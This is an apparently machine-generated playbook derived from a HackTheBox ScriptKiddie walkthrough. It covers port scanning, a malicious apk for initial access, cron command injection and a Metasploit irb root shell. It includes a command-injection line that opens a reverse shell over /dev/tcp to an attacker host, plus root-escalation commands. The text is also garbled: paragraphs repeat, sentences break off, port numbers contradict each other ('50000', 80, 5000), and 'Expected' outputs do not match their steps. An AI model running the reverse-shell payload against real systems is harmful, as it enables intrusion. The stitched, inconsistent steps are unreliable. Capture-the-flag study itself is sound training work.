# ScriptKiddie - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1017C9B694A08E40`
> Repository: darth-web/HackTheBox
> Original path: ScriptKiddie/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/ScriptKiddie/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This box has a particularly interesting premise, focused around a script kiddie and "quick-win" tools for automated exploiting. It had a Python webserver with a couple of tools including Msfvenom to create a malicious payload. I was able to get Remote Code Execution through a malicious .apk to get initial access. Then I was able to exploit a cron job via command injection to move laterally to find a user account that was able to run Metasploit as root. After running Metasploit as root, I was able to drop into an interactive Ruby shell and grab the root flag.

## Concept

This box has a particularly interesting premise, focused around a script kiddie and "quick-win" tools for automated exploiting. It had a Python webserver with a couple of tools including Msfvenom to create a malicious payload. I was able to get Remote Code Execution through a malicious .apk to get initial access. Then I was able to exploit a cron job via command injection to move laterally to find a user account that was able to run Metasploit as root. After running Metasploit as root, I was able to drop into an interactive Ruby shell and grab the root flag.

## Objective

Reproduce the documented solution for ScriptKiddie - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Port 50000 (HTTP)
- Port 50000 (HTTP) (command 2)
- Privilege Escalation

## Tools

nmap, netcat, python, file

## Phases

### enumeration: Enumeration

Having added the $machine_IP to the /etc/hosts file, I used Rustscan to pick up open ports which were then fed to Nmap for a more thorough scan This resulted in two ports - 22 (SSH) and 80 (HTTP). I initially targeted Port 80 as SSH isn't usually a priority (I usually try password guessing - admin, root, box name and default passwords and they didn't work this time around). The target was running a Python webserver on port 5000

**Expected:** rustscan -a scriptkiddie.htb -- -A -sV -sC -T4 -v

-sC - Script Scan
-sV - Version Scan
-T4 - Timing Template
-A  - Aggresive Scan Options
-vv - Verbosity level

.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

Open $machine_IP:22
Open $machine_IP:5000

PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    syn-ack ttl 63 Werkzeug httpd 0.16.1 (Python 3.8.5)
|_http-title: k1d'5 h4ck3r t00l5
| http-methods: 
|_  Supported Methods:

### analysis: Port 50000 (HTTP)

This looks to be a standard webpage with a GUI like interface for easy output of Nmap results, Msfvenom payloads and Searchsploit search functionality, ideal for a script kiddie, hence the name. I am able to run an Nmap scan on the machine with the machine IP and it outputs legitimate results. I am able to do the same for a Msfvenom payload. Since the Msfvenom payload page has a file upload functionality, this gets my spidey-senses going and since there is already an instance of Searchsploit, I

```bash
find /home/pwn -type f -readable -ls 2>/dev/null
```

**Expected:** output of Nmap results, Msfvenom payloads and Searchsploit search functionality, ideal for a script kiddie, hence the name.

### analysis: Port 50000 (HTTP) (command 2)

This looks to be a standard webpage with a GUI like interface for easy output of Nmap results, Msfvenom payloads and Searchsploit search functionality, ideal for a script kiddie, hence the name. I am able to run an Nmap scan on the machine with the machine IP and it outputs legitimate results. I am able to do the same for a Msfvenom payload. Since the Msfvenom payload page has a file upload functionality, this gets my spidey-senses going and since there is already an instance of Searchsploit, I

Documented artifact:
kid@scriptkiddie:~/logs$ echo 'a b $(bash -c "bash -i &>/dev/tcp/$lhost/8888 0>&1")' > hackers

**Expected:** output of Nmap results, Msfvenom payloads and Searchsploit search functionality, ideal for a script kiddie, hence the name.

### privilege_escalation: Privilege Escalation

I was able to pick up the reverse shell and running sudo -l showed that the pwn user can run metasploit as root. Once in Metasploit, I drop to the integrated Ruby shell with the irb command I can use specific command syntax - system("command") to run bash commands and can extend this to do a file read. However, I want a root shell so I can use the system("bash") command from the irb shell to get a root shell.

**Expected:** msf6 > irb
[*] Starting IRB shell...
[*] You are in the "framework" object

## Source

- Repository: `darth-web/HackTheBox`
- Path: `ScriptKiddie/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/ScriptKiddie/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
